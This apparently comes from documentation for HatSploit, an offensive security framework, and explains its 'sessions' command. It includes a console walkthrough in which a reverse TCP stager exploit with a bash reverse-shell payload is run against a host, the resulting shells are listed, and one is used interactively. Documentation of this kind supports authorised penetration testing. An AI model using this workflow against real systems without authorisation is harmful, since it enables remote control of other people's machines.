HatSploit sessions are handled connections (reverse shells) saved as images in storage. You can send commands to them, close them or interact with them.

For managing sessions, HatSploit has a `sessions` command.

```
Usage: sessions <option> [arguments]

  -l, --list                   List all opened sessions.
  -i, --interact <session_id>  Interact with specified session.
  -c, --close <session_id>     Close specified session.
```

Sessions have an id, platform, type, host and port. Type can be for example `shell` (simple shell connection). Platforms can be for example `macos` or `windows` or also `iphoneos`. Host and port are connected.

## Opening Session

You cannot open a session manually, you can just use a module that handles a session after execution, for example, `unix/stager/reverse_tcp`.

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> run
[*] Listening on port 8888...
[*] Connecting to 192.168.1.95...
[*] Establishing connection...
[*] Sending payload stage...
[*] Executing payload...
[*] Listening on port 8888...
[*] Connecting to 192.168.1.95...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Reverse TCP Stager)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host            Port    Latitude      Longitude    
    --    --------    ----     ----            ----    --------      ---------    
    0     unix        shell    192.168.1.95    8888    [redacted]    [redacted] 
 
(hsf: exploit: Reverse TCP Stager)> 
```

## Listing Sessions

For getting a list of all opened sessions, you can use `sessions -l`.

```
(hsf: exploit: Reverse TCP Stager)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host            Port    Latitude      Longitude
    --    --------    ----     ----            ----    --------      ---------
    0     unix        shell    192.168.1.95    8888    [redacted]    [redacted] 
    1     unix        shell    192.168.1.95    8888    [redacted]    [redacted] 
    2     unix        shell    192.168.1.95    8888    [redacted]    [redacted] 
 
(hsf: exploit: Reverse TCP Stager)> 
```

## Closing Session

You can close an opened session just knowing its platform and id. Use `sessions -c <session_id>`.

## Interacting with Session

To interact with session, you can use `sessions -i <session_id>`.

```
(hsf: exploit: Reverse TCP Stager)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

sh -i
sh: no job control in this shell
sh-3.2$ whoami
enty8080
sh-3.2$ 
```